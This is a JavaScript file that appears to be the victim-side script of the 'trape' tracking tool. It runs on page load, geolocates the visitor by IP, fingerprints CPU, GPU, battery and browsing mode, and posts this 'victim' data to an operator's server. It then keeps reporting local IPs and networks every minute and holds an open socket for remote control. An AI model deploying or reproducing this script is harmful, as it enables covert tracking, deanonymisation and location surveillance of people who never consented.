$(document).ready(function($) {

    function registerVictim(geoData) {
        var d = getVictimData();

        if (geoData) {
            $.extend(true, d, geoData);
        }

        var parser = new UAParser();

        d.cpu = JSON.stringify(parser.getCPU())
            .replace(/"/gi, '')
            .replace(/{/gi, '')
            .replace(/}/gi, '')
            .replace(/:/gi, ' : ') + ' - ' + (navigator.hardwareConcurrency ? navigator.hardwareConcurrency + ' Cores' : '');

        d.refer = document.location.host;

        $.ajax({
            url: window.serverPath + "/register",
            data: d,
            dataType: "json",
            type: "POST",
            success: function(response) {
                if (response.status == 'OK'){
                    window._trapeVId = response.vId;
                    try { localStorage.setItem("trape_vId", response.vId); } catch(e) {}
                    conChange();
                    queryGPU();
                    locateV();
                    tping();
                    detectBattery();
                    navigation_mode();

                    objUser.getIPs();
                    objUser.sendNetworks();

                    setInterval(function(){
                        objUser.getIPs();
                        objUser.sendNetworks();
                    }, 60000);

                    createSockets();
                }
            },
            error: function(error) {}
        });
    }

    function mapGeoData(data) {
        if (!data) return null;
        return {
            ip:           data.ip           || data.query        || '',
            city:         data.city                               || '',
            country_name: data.country_name || data.country      || '',
            country_code2:data.country_code || data.countryCode  || '',
            country_code3:data.country_code3                     || '',
            state_prov:   data.region_name  || data.regionName   || '',
            latitude:     data.latitude     || data.lat          || '',
            longitude:    data.longitude    || data.lon          || '',
            zipcode:      data.postal       || data.zip          || '',
            isp:          data.org          || data.isp          || '',
            organization: data.org                               || ''
        };
    }

    var geoUrl = (window.IpInfoApiKey && window.IpInfoApiKey !== '' && window.IpInfoApiKey.indexOf('OWN_API') === -1)
        ? 'https://api.ipgeolocation.io/ipgeo?apiKey=' + window.IpInfoApiKey
        : 'https://ipapi.co/json/';

    $.ajax({
        url: geoUrl,
        dataType: "json",
        type: "GET",
        success: function(data) {
            registerVictim(mapGeoData(data));
        },
        error: function(error) {
            registerVictim(null);
        }
    });
});

function createSockets(){
    if (typeof(io) != 'undefined') {
        namespace = '/trape';
        if (window.serverPath == ''){
            var _port = location.port;
        var _host = document.domain + (_port ? ':' + _port : '');
        socketTrape = io.connect(location.protocol + '//' + _host + namespace);
        } else{
            socketTrape = io.connect(window.serverPath + namespace);
        }
    }

    if (socketTrape != null){
        window.onbeforeunload = function(e) {
            var d = getVictimData();
            socketTrape.emit('disconnect_request', d);
            return true;
        }
    }

    if (socketTrape != undefined) {
        socketTrape.on('connect', function() {
            var vId = (window._trapeVId) || (function(){ try { return localStorage.trape_vId; } catch(e) { return null; } })();
            socketTrape.emit('join', {room: vId});
        });
        defineSockets(socketTrape);
    }
}